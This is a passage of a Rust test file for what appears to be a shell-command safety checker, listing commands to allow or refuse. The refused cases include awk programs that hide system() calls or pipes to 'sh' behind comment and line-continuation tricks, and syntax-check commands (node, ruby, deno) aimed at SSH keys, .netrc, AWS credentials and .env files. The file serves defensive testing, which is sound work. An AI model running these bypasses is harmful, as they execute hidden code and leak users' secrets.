use super::*;

fn check(cmd: &str) -> bool {
    is_safe_command(cmd)
}

/// Review of P9744. awk ends a `#` comment at the newline whatever precedes it, but the literal
/// scanner reads a `"` or `/` inside the comment as opening a literal and `\` as escaping the
/// newline, so it blanked the next line. `/usr/bin/awk` runs the `system` call. A backslash
/// before a newline, and a `#` that cannot be proved a plain comment, make the program unreadable.
#[test]
fn review_p9744_a_comment_cannot_hide_the_next_line_from_the_awk_checks() {
    for cmd in [
        "awk 'BEGIN { # \"\\\\\\\nsystem(\"echo RAN\") }'",
        "awk '# \"\\\\\\\nBEGIN { system(\"echo RAN\") }'",
        "awk 'BEGIN { x = 1 } # \"\\\\\\\nEND { print \"y\" | \"sh\" }'",
        "awk 'BEGIN { # \"\\\\\\\nprint \"y\" > \"/tmp/out\" }'",
        "awk 'BEGIN{ sys\\\ntem(\"echo RAN\") }'",
        "awk 'BEGIN { if (1) /#/ ; system(\"id\") }'",
        "awk 'BEGIN { x = 1 # note \"q\"\n}'",
        "awk 'BEGIN { x = 1 # a / b\n}'",
    ] {
        assert!(!check(cmd), "expected refusal: {cmd}");
    }
    assert!(check("awk '{ print $1 } # first column' file"));
}

/// Review of P9744. `node --check` prints the offending source line of the file it parses, the
/// same leak as `ruby -c`, so its operand is put through the secret check, as is `deno check`'s.
#[test]
fn review_p9744_node_check_does_not_read_a_secret() {
    for cmd in [
        "node --check ~/.ssh/id_ed25519", "node -c ~/.ssh/id_ed25519", "node --check ~/.netrc", "node --check /root/.aws/credentials",
        "node -c ./sshdir/id_ed25519", "node --check .env", "node --check=~/.netrc", "node -c~/.netrc",
        "node --check ~/.config/gh/hosts.yml", "node --check ~/.claude.json", "deno check ~/.netrc", "deno check ~/.ssh/id_ed25519",
        "deno check .env", "deno check ./sshdir/id_ed25519",
    ] {
        assert!(!check(cmd), "expected refusal: {cmd}");
    }
    assert!(check("deno check src/main.ts"), "expected allowed: deno check src/main.ts");
    let dir = tempfile::tempdir().expect("tempdir");
    let at = dir.path().canonicalize().expect("canonical");
    std::fs::write(at.join("app.js"), "let x = 1;\n").expect("write");
    let there = at.to_string_lossy().into_owned();
    let root = crate::pathctx::Root::Known(there.clone());
    let _project = crate::pathctx::enter(crate::pathctx::PathCtx::new(Some(there), root, None));
    for cmd in ["node --check app.js", "node -c app.js"] {
        assert!(check(cmd), "expected allowed: {cmd}");
    }
}

/// P9744. An awk program is refused when the spelled or the shell-unescaped text runs a command,
/// and when the word is the untagged substitution placeholder. Ruby's script operand is a read,
/// with or without `-c`, including when `-c` is clustered or the operand follows `--`. A syntax
/// check is refused when any option sits outside the closed allowlist (`-C`, `-X`, `-x`, and a
/// directory glued onto `-c`).
#[test]
fn p9744_a_syntax_check_does_not_run_code_or_read_a_secret() {
    const REFUSED: &[&str] = &[
        r#"awk 'BEGIN{system("x")}'"#, r#"awk 'BEGIN{ system ("x") }'"#, r#"awk 'BEGIN{print | "sh"}'"#,
        r#"awk 'BEGIN{"date" | getline}'"#, r#"awk BEGIN{system\(\"echo\ RAN\"\)}"#, r#"awk 'BEGIN{sys\tem("x")}'"#,
        "ruby -c ~/.ssh/id_ed25519", "ruby -c /root/.ssh/id_rsa", "ruby -c .env", "ruby -c ./.env", "ruby -cw ~/.ssh/id_ed25519",
        "ruby -c -- id_ed25519", "ruby -c -- .env", "ruby -cw ./sshdir/id_ed25519", "ruby ./.env", "ruby id_ed25519",
        "ruby ./sshdir/id_ed25519", "ruby -cC/root/.config/gh hosts.yml", "ruby -cX/root/.config/gh hosts.yml",
        "ruby -cC/root/.kube config", "ruby -cwC/root/.kube config", "ruby -cC/root/.kube -- config", "ruby -cC$HOME/.aws config",
        "ruby -cC${HOME}/.kube config", "ruby -cC/etc master.passwd", "ruby -cxsub conf", "ruby -c -C dir file", "ruby -c -X dir file",
        "ruby -c -x dir file", "ruby -c -C /root/.config/gh hosts.yml", "ruby -c -X /root/.config/gh hosts.yml",
        "ruby -c -C /root/.kube config", "ruby -cw -C /root/.kube config", "ruby -c -C /root/.kube -- config",
        "ruby -c -C $HOME/.aws config", "ruby -c -C ${HOME}/.kube config", "ruby -c -C /etc master.passwd", "ruby -c -x sub conf",
        "ruby -cE .env x.rb", "ruby -ce .env", "ruby -cscript.rb", "ruby -wc", "ruby -W2 -c", "ruby -cw -", "ruby -c -- -",
    ];
    for cmd in REFUSED {
        assert!(!check(cmd), "expected refusal: {cmd}");
    }
    let inert = crate::verdict::Verdict::Allowed(crate::verdict::SafetyLevel::Inert);
    for cmd in [
        "ruby -c script.rb", "ruby -cw script.rb", "ruby -wc script.rb", "ruby -c -- script.rb", "ruby -W2 -c script.rb", "ruby -c app.rb",
        "ruby -c", "ruby -c -", "ruby -cw", "ruby -cv", "ruby -vc", "ruby -c --", "ruby -v -c",
    ] {
        assert_eq!(crate::command_verdict(cmd), inert, "{cmd}");
    }
    assert!(check("awk '{print $1}' file"));
    assert!(check("ruby ./rakefile.rb"));
}

/// P9744. `/$(cmd)` evaluates to the old path stand-in. That word is a real substitution, so echo
/// judges it the same way it judges `$(cmd)`.
#[test]
fn p9744_a_prefixed_substitution_is_not_the_path_stand_in() {
    assert!(crate::cst::eval::argument_hides_a_substitution("/__SAFE_CHAINS_CMDSUB__"));
    let prefixed = crate::command_verdict("echo /$(hostname)");
    let bare = crate::command_verdict("echo $(hostname)");
    assert_eq!(prefixed, bare, "echo /$(hostname) must take the substitution path");
    assert!(prefixed.is_allowed(), "echo /$(hostname) is data: {prefixed:?}");
    assert!(bare.is_allowed(), "echo $(hostname) is data: {bare:?}");
}

/// P9744. One rule for every handler: an untagged substitution may land in plain data, and it
/// may not land where the word is code, a program, a path, or a command.
///
/// The substitution is `$(echo …)` or another command whose output cannot begin with `-`. A word
/// that can (`$(hostname)`, `$(id)`) is still refused by the flag probe wherever the handler would
/// read a flag, which is the 0.245.0 verdict and not this rule. `printf '%s' $(id)` stays denied
/// for that reason. awk refuses unknown text in `-v` on its own, so that assignment is not a row
/// that can allow; the awk row is the program.
#[test]
fn p9744_a_substitution_lands_only_where_the_word_is_data() {
    let rows = [
        ("echo $(hostname)", "awk $(hostname) file"),
        ("printf '%s' $(echo hello)", "awk -f $(echo prog.awk)"),
        ("grep $(echo hello) file", "grep pattern $(echo hello)"),
        ("git commit -m \"$(date)\"", "git commit -F $(echo ./msg)"),
        ("jj describe -m \"$(printf '%s' x)\"", "jj -R $(echo ./repo) log"),
        ("sed -l $(echo 80) 's/a/b/' ./file.txt", "sed -e $(echo 's/a/b/') ./file.txt"),
        ("find . -name $(echo hello)", "find . -exec $(echo echo) {} \\;"),
        ("sh -c 'echo hi' $(hostname)", "sh -c $(hostname)"),
        ("ruby ./rakefile.rb $(hostname)", "ruby $(hostname)"),
        ("[ -z \"$(hostname)\" ]", "[ -f $(hostname) ]"),
    ];
    for (data, effect) in rows {
        assert!(check(data), "data position must allow: {data}");
        assert!(!check(effect), "code or path position must refuse: {effect}");
    }
    assert!(check("git commit -m \"$(cat <<'EOF'\nx\nEOF\n)\""));
    assert!(check("jj describe -m \"$(date)\""));
    assert!(!check("awk -v n=$(echo 1) '{print n}' file"));
    assert!(!check("printf '%s' $(id)"));
    let inert = crate::verdict::Verdict::Allowed(crate::verdict::SafetyLevel::Inert);
    for cmd in [
        "echo \"$(ls)\"",
        "echo $(case A in *) echo a;; esac)",
        "echo $(echo $(ls))",
        "echo $(git status)",
        "echo $(ls)",
        "echo $(mise activate bash --shims)",
        "while [ $(wc -l < /tmp/x) -lt 10 ]; do sleep 5; done",
    ] {
        assert_eq!(crate::command_verdict(cmd), inert, "{cmd}");
    }
}

safe! {
    grep_foo: "grep foo file.txt",
    jq_key: "jq '.key' file.json",
    base64_d: "base64 -d",
    xxd_file: "xxd some/file",
    pgrep_ruby: "pgrep -l ruby",
    ruby_syntax_check: "ruby -c script.rb",
    bash_syntax_check: "bash -n script.sh",
    bash_syntax_check_path: "bash -n /etc/profile",
    bash_help: "bash --help",
    bash_version: "bash --version",
    zsh_syntax_check: "zsh -n ~/.zshrc",
    zsh_help: "zsh --help",
    zsh_version: "zsh --version",
    mise_activate_bash: "mise activate bash",
    mise_activate_bash_shims: "mise activate bash --shims",
    mise_activate_zsh: "mise activate zsh",
    mise_activate_quiet: "mise activate --quiet",
    mise_activate_substitution: "echo $(mise activate bash --shims)",

    eval_mise_activate: "eval \"$(mise activate bash --shims)\"",
    eval_mise_activate_unquoted: "eval $(mise activate bash)",
    eval_mise_activate_backtick: "eval `mise activate bash`",
    eval_two_mise_activates: "eval \"$(mise activate bash)\" \"$(mise activate zsh)\"",
    eval_mise_activate_stderr_devnull: "eval \"$(mise activate bash 2>/dev/null)\"",
    eval_mise_activate_stderr_merge: "eval \"$(mise activate bash 2>&1)\"",
    eval_mise_activate_stdout_devnull: "eval \"$(mise activate bash > /dev/null)\"",

    ruby_syntax_check_absolute_path: "ruby -c /tmp/foo.rb",
    ruby_help: "ruby --help",
    ruby_version: "ruby --version",

    mount_bare: "mount",
    mount_list_flag: "mount -l",
    mount_filter_tmpfs: "mount -t tmpfs",
    mount_filter_tmpfs_long: "mount --types tmpfs",
    mount_show_labels: "mount --show-labels",
    mount_pipe_grep: "mount | grep tmpfs",

    findmnt_bare: "findmnt",
    findmnt_tmpfs: "findmnt -t tmpfs",
    findmnt_tmpfs_long: "findmnt --types tmpfs",
    findmnt_target: "findmnt /tmp",
    findmnt_df_format: "findmnt -D",
    findmnt_json: "findmnt --json -t tmpfs",
    findmnt_source: "findmnt -S /dev/disk1s1",

    mountpoint_path: "mountpoint /tmp",
    mountpoint_quiet: "mountpoint -q /tmp",
    mountpoint_show: "mountpoint --show /tmp",

    df_bare: "df",
    df_human: "df -h",
    df_posix_k: "df -Pk .",
    df_bsd_flags: "df -b -c -g -I -m -n -Y -,",
    df_bsd_libxo: "df --libxo json .",
    df_bsd_libxo_glued: "df --libxo=xml -h",
    df_gnu_output: "df --output=source,size,used,avail,pcent,target -h",
    df_gnu_types: "df -B 1M -t apfs -x devfs -T --total --inodes",
    gdf_human_total: "gdf -h --total --local --no-sync",

    apropos_keyword: "apropos foo",
    apropos_section: "apropos -s 1 grep",
    apropos_debug: "apropos -d foo",
    whatis_keyword: "whatis grep",
    whatis_section: "whatis -s 8 mount",
    manpath_bare: "manpath",
    manpath_long: "manpath -L",
    manpath_quiet: "manpath -q",
    look_word: "look hello",
    look_with_file: "look hello /usr/share/dict/words",
    look_ignore_case: "look -f Hello",
    look_terminate: "look -t : foo:",
    mandoc_bare: "mandoc",
    mandoc_file: "mandoc /usr/share/man/man1/ls.1",
    mandoc_format_html: "mandoc -T html /usr/share/man/man1/ls.1",
    mandoc_output_opts: "mandoc -O indent=4 -T utf8 manpage.1",
    mandoc_warning_level: "mandoc -W warning manpage.1",
    mandoc_mdoc_format: "mandoc -mdoc /usr/share/man/man1/ls.1",
    mandoc_man_format: "mandoc -man manpage.1",
    demandoc_bare: "demandoc",
    demandoc_file: "demandoc /usr/share/man/man1/ls.1",
    demandoc_words: "demandoc -w manpage.1",

    pandoc_file_stdout: "pandoc README.md",
    pandoc_from_to_stdout: "pandoc -f markdown -t html README.md",
    pandoc_long_from_to_wrap: "pandoc --from=gfm --to=plain --wrap=none README.md",
    pandoc_standalone_toc_var: "pandoc -s --toc --toc-depth=2 -V title=Spec docs/spec.md",
    pandoc_citeproc_bib: "pandoc --citeproc --bibliography=refs.bib --csl=ieee.csl paper.md",
    pandoc_mathjax_optional: "pandoc --standalone --mathjax --syntax-highlighting=pygments notes.md",
    pandoc_list_formats: "pandoc --list-input-formats",

    pcre2test_bare: "pcre2test",
    pcre2test_version: "pcre2test --version",
    pcre2test_version_short: "pcre2test -v",
    pcre2test_help: "pcre2test --help",
    pcre2test_compile_opts: "pcre2test -C",
    pcre2test_specific_opt: "pcre2test -C jit",
    pcre2test_input_file: "pcre2test patterns.txt",
    pcre2test_jit: "pcre2test -jit patterns.txt",
    pcre2test_8bit: "pcre2test -8 patterns.txt",
    pcre2test_stack_size: "pcre2test -S 64 patterns.txt",
    pcre2test_unittest: "pcre2test -unittest",
    pcretest_basic: "pcretest patterns.txt",

    numfmt_bare: "numfmt",
    numfmt_to_iec: "numfmt --to=iec 1024",
    numfmt_from_to: "numfmt --from=auto --to=si 1500000",
    numfmt_field: "numfmt --field 2 --to=iec",
    numfmt_header: "numfmt --header --to=iec",
    numfmt_zero_terminated: "numfmt -z --to=iec",
    numfmt_grouping: "numfmt --grouping 1000000",
    numfmt_gnumfmt: "gnumfmt --to=iec 1024",

    csplit_simple: "csplit file.txt '/^---$/' '{*}'",
    csplit_quiet_keep: "csplit -s -k file.txt 100",
    csplit_prefix: "csplit -f part- file.txt 100",
    csplit_gnu_long: "csplit --prefix part- --digits 3 file.txt 100",
    csplit_gcsplit: "gcsplit -k -s -f part- file.txt 100",

    scalar_list: "scalar list",
    scalar_diagnose: "scalar diagnose",
    scalar_diagnose_path: "scalar diagnose /repo",
    scalar_help: "scalar --help",
    scalar_version: "scalar --version",

    stapler_validate: "stapler validate /Apps/Foo.app",
    stapler_validate_quiet: "stapler validate -q App.app",
    stapler_validate_verbose: "stapler validate -v App.app",

    xcrun_swift_format_lint: "xcrun swift-format lint Sources/",
    xcrun_swift_format_lint_flags: "xcrun swift-format lint -r -p -s --color-diagnostics Sources/ Tests/",
    xcrun_swift_format_lint_config: "xcrun swift-format lint --configuration .swift-format.json Sources/App.swift",
    xcrun_swift_format_lint_ranges: "xcrun swift-format lint --lines 10:25 --offsets 0:120 --assume-filename Main.swift",
    xcrun_sdk_swift_format_lint: "xcrun --sdk macosx swift-format lint --recursive --strict Sources/",
    swift_format_lint_direct: "swift-format lint -r Sources/",
    swift_format_version: "swift-format --version",

    safe_chains_judge: "safe-chains 'cargo test'",
    safe_chains_judge_with_pipe: "safe-chains 'mandoc -mdoc /usr/share/man/man1/ls.1'",
    safe_chains_list_commands: "safe-chains --list-commands",
    safe_chains_version_long: "safe-chains --version",
    safe_chains_version_short: "safe-chains -V",
    safe_chains_help: "safe-chains --help",
    safe_chains_level_flag: "safe-chains --level safe-read 'cargo test'",
    safe_chains_list_tools: "safe-chains --list-tools",

    tabs_bare: "tabs",
    tabs_every_8: "tabs -8",
    tabs_assembler: "tabs -a",
    tabs_assembler2: "tabs -a2",
    tabs_cobol3: "tabs -c3",
    tabs_terminal_type: "tabs -T xterm",
    tabs_positions: "tabs 1,5,9,13",

    lpstat_bare: "lpstat",
    lpstat_all_status: "lpstat -t",
    lpstat_default: "lpstat -d",
    lpstat_completed: "lpstat -W completed",
    lpstat_specific_printer: "lpstat -p HP_LaserJet",
    lpstat_remote: "lpstat -h cups.example.com:631 -t",

    lpq_bare: "lpq",
    lpq_all: "lpq -a",
    lpq_long: "lpq -l",
    lpq_specific_dest: "lpq -P HP_LaserJet",

    xccov_view_report: "xccov view Coverage.xccovreport",
    xccov_view_json: "xccov view --json Coverage.xccovreport",
    xccov_view_archive: "xccov view --archive Coverage.xccovarchive",
    xccov_diff: "xccov diff old.xccovreport new.xccovreport",
    xcresulttool_get: "xcresulttool get --path Run.xcresult",
    xcresulttool_get_with_id: "xcresulttool get --path Run.xcresult --id abc",
    xcresulttool_format_desc: "xcresulttool formatDescription --format json",
    xcresulttool_graph: "xcresulttool graph --path Run.xcresult",
    xcresulttool_version: "xcresulttool version",
    xcresulttool_metadata_get: "xcresulttool metadata get --path Run.xcresult",
    xctrace_list_devices: "xctrace list devices",
    xctrace_list_templates: "xctrace list templates",
    xctrace_version: "xctrace version",
    xctrace_export_har: "xctrace export --input Run.trace --output trace.har --har",
    xctrace_help: "xctrace help",
    xctrace_help_topic: "xctrace help record",

    cupstestppd_check: "cupstestppd printer.ppd",
    cupstestppd_quiet: "cupstestppd -q printer.ppd",
    cupstestppd_verbose: "cupstestppd -vv printer.ppd",
    cupstestppd_stdin: "cupstestppd -",
    printafm_font: "printafm Helvetica",

    delv_bare: "delv",
    delv_query: "delv example.com",
    delv_type: "delv -t AAAA example.com",
    dns_sd_browse: "dns-sd -B _http._tcp",
    dns_sd_lookup: "dns-sd -L MyService _http._tcp local.",
    dns_sd_query: "dns-sd -q example.com",
    ip2cc_bare: "ip2cc",
    ip2cc_lookup: "ip2cc 8.8.8.8",
    ipconfig_getifaddr: "ipconfig getifaddr en0",
    ipconfig_getsummary: "ipconfig getsummary en0",
    ipconfig_ifcount: "ipconfig ifcount",
    ipconfig_getiflist: "ipconfig getiflist",
    ipptool_test: "ipptool -tv ipp://printer.local/ test.test",
    ippfind_bare: "ippfind",
    ippfind_local: "ippfind --local --print",
    ldapsearch_basic: "ldapsearch -x -h ldap.example.com -b dc=example,dc=com",
    ldapsearch_anon_filter: "ldapsearch -x -LLL -b dc=example,dc=com '(uid=joe)'",
    ldapurl_compose: "ldapurl -H ldaps://ldap.example.com",
    ldapwhoami_bare: "ldapwhoami -x -h ldap.example.com",
    ldapcompare_basic: "ldapcompare -x ldap.example.com 'cn=joe,dc=example,dc=com' 'uid:joe'",
    sntp_query: "sntp pool.ntp.org",
    sntp_concurrent: "sntp --concurrent pool.ntp.org",
    unbound_host_basic: "unbound-host example.com",
    unbound_host_dnssec: "unbound-host -v example.com",
    fping_count: "fping -c 5 example.com",
    fping_alive: "fping -a -x 1 example.com",
    snmpget_basic: "snmpget -v 2c -c public host.example.com 1.3.6.1.2.1.1.1.0",
    snmpwalk_iface: "snmpwalk -v 2c -c public host.example.com 1.3.6.1.2.1.2.2",
    snmptranslate_oid: "snmptranslate 1.3.6.1.2.1.1.1.0",
    snmpbulkget_basic: "snmpbulkget -v 2c -c public host 1.3.6.1.2.1.2",
    pcp_htop_bare: "pcp-htop",

    corelist_module: "corelist Module::CoreList",
    corelist_diff: "corelist --diff 5.20.0 5.22.0",
    corelist_utils: "corelist --utils",
    uuencode_inline: "uuencode file.bin file.bin",
    uuencode_base64: "uuencode -m file.bin file.bin",
    uudecode_basic: "uudecode encoded.uu",
    b64encode_to_file: "b64encode -o out.b64 raw.bin raw.bin",
    b64decode_to_file: "b64decode -o out.bin in.b64",
    encguess_file: "encguess input.txt",
    encguess_show_suspects: "encguess -S",
    findrule_bare: "findrule",
    findrule_pattern: "findrule . -name '*.pm'",
    htmltree_file: "htmltree page.html",
    json_pp_filter: "json_pp",
    json_pp_indent: "json_pp -json_opt indent",
    json_xs_filter: "json_xs",
    scandeps_file: "scandeps.pl script.pl",
    config_data_query: "config_data --module Foo::Bar --feature opt",
    instmodsh_bare: "instmodsh",
    prove_t_dir: "prove t/",
    prove_archive: "prove --archive results.tgz t/",
    enc2xs_compile: "enc2xs -f input.ucm -o out/",
    h2ph_file: "h2ph stdio.h",
    h2xs_skeleton: "h2xs -X My::Module",
    libnetcfg_bare: "libnetcfg",
    pp_basic: "pp -o myapp script.pl",
    par_pl_run: "par.pl -A app.par MAIN",
    parl_run: "parl -A app.par MAIN",
    pl2pm_basic: "pl2pm legacy.pl",
    pod2html_to_file: "pod2html --infile Module.pm --outfile Module.html",
    pod2man_basic: "pod2man Module.pm Module.1",
    pod2text_basic: "pod2text Module.pm",
    pod2usage_basic: "pod2usage Module.pm",
    pod2readme_basic: "pod2readme Module.pm",
    podchecker_basic: "podchecker Module.pm",
    xgettext_pl_basic: "xgettext.pl -o messages.po lib/Foo.pm",
    xsubpp_basic: "xsubpp Module.xs",
    headerdoc2html_basic: "headerdoc2html -o docs/ Header.h",
    gatherheaderdoc_basic: "gatherheaderdoc docs/",

    dscacheutil_query_user: "dscacheutil -q user -a name root",
    dscacheutil_statistics: "dscacheutil -statistics",
    dscacheutil_cachedump: "dscacheutil -cachedump",
    dsmemberutil_check: "dsmemberutil checkmembership -u 501 -G admin",
    dsmemberutil_getuuid: "dsmemberutil getuuid -u 501",
    nfsstat_bare: "nfsstat",
    nfsstat_client: "nfsstat -c",
    nfsstat_server: "nfsstat -s",
    dyld_usage_bare: "dyld_usage",
    dyld_usage_json: "dyld_usage -j",
    hostid_bare: "hostid",
    hostinfo_bare: "hostinfo",
    machine_bare: "machine",
    pagesize_bare: "pagesize",
    logname_bare: "logname",
    glogname_bare: "glogname",
    users_bare: "users",
    gusers_bare: "gusers",
    guname_alias: "guname -a",
    gwho_alias: "gwho",
    gwhoami_alias: "gwhoami",
    pinky_bare: "pinky",
    pinky_long: "pinky -l",
    hpmdiagnose_bare: "hpmdiagnose",
    tbtdiagnose_bare: "tbtdiagnose",
    viewdiagnostic_path: "viewdiagnostic /tmp/crash.ips",
    lastcomm_bare: "lastcomm",
    lastcomm_filter: "lastcomm someuser",
    mesg_bare: "mesg",
    mesg_n: "mesg n",
    mesg_y: "mesg y",
    path_helper_sh: "path_helper -s",
    path_helper_csh: "path_helper -c",
    pcsstatus_bare: "pcsstatus",

    asn1Decoding_basic: "asn1Decoding pkix.asn cert.der Certificate",
    danetool_check: "danetool --check example.com",
    danetool_tlsa: "danetool --tlsa-rr --host www.example.com --load-certificate cert.pem",
    ocsptool_request_info: "ocsptool --request-info --load-request req.der",
    p11tool_list_tokens: "p11tool --list-tokens",
    p11tool_info: "p11tool --info 'pkcs11:token=foo'",
    tpmtool_list: "tpmtool --list",
    klist_bare: "klist",
    klist_caches: "klist --list-caches",
    klist_test: "klist -s",
    krb5_config_libs: "krb5-config --libs",
    krb5_config_cflags: "krb5-config --cflags krb5",
    kcc_help: "kcc --help",
    checkLocalKDC_bare: "checkLocalKDC",
    idn_to_ascii: "idn --idna-to-ascii example.com",
    idn2_lookup: "idn2 --lookup example.com",
    derq_query: "derq query -f cert.der",
    cc_fips_test_bare: "cc_fips_test",
    sha224_file: "sha224 file.txt",
    sha256_file: "sha256 file.txt",
    sha512_file: "sha512 file.txt",
    sha224sum_basic: "sha224sum file.txt",
    sha384sum_basic: "sha384sum file.txt",
    gsha224sum_alias: "gsha224sum file.txt",
    gsha384sum_alias: "gsha384sum file.txt",

    pg_amcheck_basic: "pg_amcheck --all",
    pg_verifybackup_basic: "pg_verifybackup /backup",
    pg_waldump_basic: "pg_waldump 000000010000000000000001",
    pg_walsummary_basic: "pg_walsummary summary.bin",
    pg_test_timing_bare: "pg_test_timing",
    oid2name_bare: "oid2name",
    bsqldb_help: "bsqldb -h",
    tsql_compile_info: "tsql -C",
    odbc_config_libs: "odbc_config --libs",
    odbcinst_query_dsn: "odbcinst -q -s",
    odbcinst_query_drivers: "odbcinst -q -d",

    cmpdylib_basic: "cmpdylib old.dylib new.dylib",
    dyld_info_help: "dyld_info --help",
    dyld_info_segments: "dyld_info -segments /usr/lib/libSystem.B.dylib",
    dwarfdump_uuid: "dwarfdump --uuid binary",
    dwarfdump_verify: "dwarfdump --verify file.dSYM",
    llvm_otool_help: "llvm-otool --help",
    pagestuff_all: "pagestuff binary -a",
    unwinddump_basic: "unwinddump binary",
    lorder_files: "lorder a.o b.o c.o",
    lldb_version: "lldb --version",
    lldb_help: "lldb --help",

    aclocal_bare: "aclocal",
    aclocal_install: "aclocal --install -I m4",
    autoheader_bare: "autoheader",
    autom4te_help: "autom4te --help",
    autoreconf_install: "autoreconf -fvi",
    autoscan_bare: "autoscan",
    autoupdate_bare: "autoupdate",
    autopoint_force: "autopoint --force",
    gettextize_dry_run: "gettextize --dry-run",
    libtool_help: "libtool --help",
    libtoolize_install: "libtoolize --install --force",
    glibtool_help: "glibtool --help",
    glibtoolize_install: "glibtoolize --install",
    bison_basic: "bison grammar.y",
    bison_output: "bison -d -o parser.c grammar.y",
    yacc_basic: "yacc grammar.y",
    byacc_basic: "byacc -d grammar.y",
    flex_basic: "flex scanner.l",
    flex_output: "flex -o scanner.c scanner.l",
    gperf_bare: "gperf keywords.gperf",
    gperf_output: "gperf --output-file=hash.c keywords.gperf",
    re2c_basic: "re2c -o scan.c scan.re",
    re2go_basic: "re2go -o scan.go scan.re",
    re2rust_basic: "re2rust -o scan.rs scan.re",
    yapp_basic: "yapp grammar.yp",
    eyapp_basic: "eyapp grammar.eyp",
    pkgbuild_component: "pkgbuild --component App.app --identifier com.example MyApp.pkg",
    productbuild_synth: "productbuild --synthesize --package MyApp.pkg dist.xml",

    touch_basic: "touch file.txt",
    gtouch_basic: "gtouch file.txt",
    cp_basic: "cp source.txt dest.txt",
    mv_basic: "mv old.txt new.txt",
    ln_symbolic: "ln -s ./target hosts",
    rmdir_basic: "rmdir empty/",
    mkfifo_basic: "mkfifo /tmp/myfifo",
    afscexpand_basic: "afscexpand file.txt",
    chflags_immutable: "chflags uchg secret.txt",
    rdfind_basic: "rdfind -dryrun true /tmp",
    mtree_check: "mtree -p /tmp",
    xattr_list: "xattr file.txt",
    drutil_info: "drutil info",
    fs_usage_bare: "fs_usage",
    lsbom_list: "lsbom Receipt.bom",
    sync_bare: "sync",
    quota_user: "quota -u",

    p11tool_listall: "p11tool --list-all",
    sha1_file: "sha1 file.txt",
    sha224sum_check: "sha224sum -c sums.txt",
    idn_punycode: "idn --punycode-decode xn--mnchen-3ya",

    dwarfdump_help2: "dwarfdump --help",
    indent_format: "indent file.c",
    ctags_create: "ctags src/*.c",

    bison_grammar: "bison -d grammar.y",
    flex_lex: "flex scan.l",
    yapp_compile: "yapp grammar.yp",
    re2c_compile: "re2c -o scan.c scan.re",
    pkgbuild_pkg2: "pkgbuild --component App.app --identifier com.foo Pkg.pkg",

    derez_basic: "DeRez resource.rsrc",
    plistbuddy_print: "PlistBuddy -c 'Print :Foo' /tmp/info.plist",
    hdiutil_info: "hdiutil info",
    hdiutil_verify: "hdiutil verify image.dmg",
    scutil_dns: "scutil --dns",
    smbutil_lookup: "smbutil lookup server",
    shazam_signature: "shazam signature --input audio.m4a --output sig.shazamsignature",
    open_url: "open -u https://example.com",
    osacompile_e: "osacompile -e 'beep' -o beep.scpt",
    osalang_list: "osalang -l",
    reset_terminal: "reset",
    uttype_all: "uttype --all",
    wdutil_info: "wdutil info",
    assetutil_info: "assetutil -I Assets.car",
    logger_msg: "logger 'test message'",
    screen_list: "screen -ls",

    aa_list: "aa list",
    aa_archive: "aa archive -d src -o out.aar",
    aea_id: "aea id",
    xar_list: "xar -t -f file.xar",
    bzcmp_compare: "bzcmp a.bz2 b.bz2",
    xzdec_basic: "xzdec",
    zless_view: "zless file.gz",
    ditto_copy: "ditto src/ dest/",
    zip_create: "zip archive.zip file.txt",
    zipgrep_search: "zipgrep pattern archive.zip",
    funzip_first: "funzip archive.zip",

    at_list: "at -l",
    atq_bare: "atq",
    pgrep_list: "pgrep -l ssh",
    vmmap_help: "vmmap -h",
    kextstat_bare: "kextstat",
    klist_cdhashes_bare: "klist_cdhashes",
    nettop_bare: "nettop",
    lskq_all: "lskq -a",
    lsmp_bare: "lsmp -a",
    lsvfs_bare: "lsvfs",
    taskinfo_bare: "taskinfo",
    iostat_bare: "iostat",
    ipcs_bare: "ipcs",
    caffeinate_bare: "caffeinate",
    lsappinfo_list: "lsappinfo list",
    spindump_bare: "spindump",
    trace_plans: "trace plans",
    ktrace_info: "ktrace info",

    agy_version: "agy --version",
    agy_version_short: "agy -V",
    agy_help: "agy --help",
    agy_changelog: "agy changelog",
    agy_help_sub: "agy help",
    agy_help_topic: "agy help conversations",
    agy_plugin_list: "agy plugin list",
    agy_plugins_list: "agy plugins list",
    agy_plugin_help: "agy plugin --help",
    sample_pid: "sample 48066",
    sample_pid_duration: "sample 48066 1",
    sample_pid_duration_interval: "sample 48066 5 100",
    sample_by_name: "sample httpd",
    sample_with_may_die: "sample 48066 1 -mayDie",
    sample_with_full_paths: "sample 48066 -fullPaths",
    sample_with_max_thread_count: "sample 48066 -allMaxThreadCount 8",
    sample_with_pipe: "sample 48066 1 2>&1 | head -100",
    sample_redirect_to_tmp: "sample 48066 1 > /tmp/profile.txt",

    railway_status: "railway status",
    railway_status_json: "railway status --json",
    railway_whoami: "railway whoami",
    railway_logs_service: "railway logs --service web --json",
    railway_logs_with_filter: "railway logs --service worker --filter ERROR --tail 100",
    railway_metrics: "railway metrics --service web --cpu --since 1h",
    railway_deployment_list: "railway deployment list --service web --limit 5",
    railway_environment_list: "railway environment list",
    railway_service_list: "railway service list",
    railway_volume_list: "railway volume list",
    railway_login: "railway login",
    railway_login_browserless: "railway login --browserless",
    railway_link: "railway link --project myproj --environment staging",
    railway_unlink: "railway unlink --yes",

    render_whoami: "render whoami",
    render_workspaces: "render workspaces",
    render_workspace_current: "render workspace current",
    render_services: "render services",
    render_services_instances: "render services instances",
    render_logs_tail: "render logs --resources srv-xxx --tail",
    render_deploys_list: "render deploys list",
    render_jobs_list: "render jobs list",
    render_blueprints_validate: "render blueprints validate render.yaml",
    render_login: "render login",

    northflank_get_service: "northflank get service --project myproj --service web",
    northflank_list_projects: "northflank list projects",
    northflank_logs: "northflank logs --project myproj --service web --follow",
    northflank_metrics: "northflank metrics --project myproj --service web",
    northflank_context_ls: "northflank context ls",
    northflank_login: "northflank login --token abc",

    cx_stacks_list: "cx stacks list",
    cx_services_list: "cx services list -s mystack",
    cx_processes_list: "cx processes list -s mystack",
    cx_env_vars_list: "cx env-vars list -s mystack",
    cx_tail: "cx tail -s mystack",
    cx_users_list: "cx users list",
    cx_config_list: "cx config list",
    cx_config_use: "cx config use",

    hey_boxes: "hey boxes",
    hey_box_imbox: "hey box imbox",
    hey_threads: "hey threads thread-id-123",
    hey_drafts: "hey drafts",
    hey_calendars: "hey calendars",
    hey_recordings_with_dates: "hey recordings cal-123 --starts-on 2026-01-01 --ends-on 2026-01-31",
    hey_todo_list: "hey todo list",
    hey_timetrack_current: "hey timetrack current",
    hey_journal_list: "hey journal list",
    hey_auth_status: "hey auth status",
    getconf_page_size: "getconf PAGE_SIZE",
    ls_la: "ls -la",
    wc_l: "wc -l file.txt",
    ps_aux: "ps aux",
    ps_ef: "ps -ef",
    top_l: "top -l 1 -n 10",
    uuidgen: "uuidgen",
